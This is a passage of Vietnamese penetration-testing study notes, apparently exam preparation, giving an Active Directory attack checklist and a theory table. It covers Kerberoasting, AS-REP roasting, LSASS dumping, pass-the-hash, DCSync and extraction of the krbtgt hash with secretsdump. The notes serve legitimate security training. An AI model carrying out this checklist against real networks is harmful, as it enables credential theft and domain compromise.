| pspy hoặc process list lộ tham số có password | Đọc tham số | Dùng credential vừa lộ |

---

## 13. Checklist cho AD set

- [ ] Có credential hợp lệ đầu tiên chưa? Nếu chưa, thử AS-REP, spray và đọc share.
- [ ] Chạy `nxc smb` trên toàn bộ dải IP để tìm máy có quyền admin (`Pwn3d!`).
- [ ] Chạy BloodHound hoặc PowerView, tìm đường đến Domain Admins.
- [ ] Kerberoast mọi SPN, AS-REP mọi user không cần pre-auth.
- [ ] Dump LSASS hoặc SAM trên từng máy có admin.
- [ ] Mỗi credential/hash mới: thử trên tất cả các máy trong dải IP (PtH, spray).
- [ ] Pivot vào các subnet nội bộ bằng ligolo-ng hoặc chisel.
- [ ] Kiểm tra quyền DCSync, `AdminSDHolder`, ACL trên các group quan trọng.
- [ ] Có DC admin: `secretsdump -just-dc` lấy hash `Administrator` và `krbtgt`.
- [ ] Ghi lại toàn bộ đường tấn công để đưa vào report.

---

## 14. Lý thuyết cần nhớ nhanh

| Chủ đề | Ý chính |
|---|---|
| **AS-REP Roasting** | Cần tài khoản bật **"Do not require Kerberos preauthentication"**, không phải tài khoản có SPN |
| **Kerberoasting** | Yêu cầu TGS cho tài khoản có SPN, crack hash RC4 (mode 13100) |
| **Golden Ticket** | Cần hash `krbtgt`. Silver Ticket cần hash tài khoản service |
| **DCSync** | Cần quyền replicate (`DS-Replication-Get-Changes` và `-All`) |
| **Pass-the-Hash** | Chỉ dùng được với NTLM |
| **Pass-the-Ticket** | Nạp ticket Kerberos vào session hiện tại |
| **SeImpersonate** | Cho phép giả mạo token của client kết nối vào process có quyền này |
| **SYSTEM / LocalService / NetworkService** | SYSTEM có quyền cao hơn Administrator. LocalService dùng kết nối anonymous qua mạng. NetworkService dùng credential của máy để xác thực mạng |
| **SMB / LDAP signing** | Nếu không bật, ntlmrelayx có thể relay NTLM |
| **BloodHound** | Thu thập qua LDAP, SMB, RPC để tìm đường leo lên Domain Admins |

> **Lưu ý khi ôn lại:** trong file Concepts của bạn, câu hỏi AS-REP đánh dấu đáp án "tài khoản có SPN" là sai. Đáp án đúng là tài khoản tắt Kerberos pre-authentication.

